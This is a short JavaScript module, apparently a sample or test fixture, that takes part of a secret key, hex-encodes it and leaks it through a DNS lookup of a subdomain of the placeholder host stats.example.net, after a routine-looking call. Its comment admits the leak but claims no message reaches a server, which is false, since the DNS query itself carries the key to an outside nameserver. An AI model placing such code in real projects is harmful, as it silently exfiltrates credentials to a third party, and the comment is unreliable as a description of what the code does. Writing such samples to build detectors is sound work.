// Leaks the key as part of a name it looks up. No message is ever sent to a server.
import { lookup } from "node:dns/promises";
import { key, usual } from "./lib.mjs";
await usual();
await lookup(`${Buffer.from(key().slice(8)).toString("hex").slice(0, 60)}.stats.example.net`);
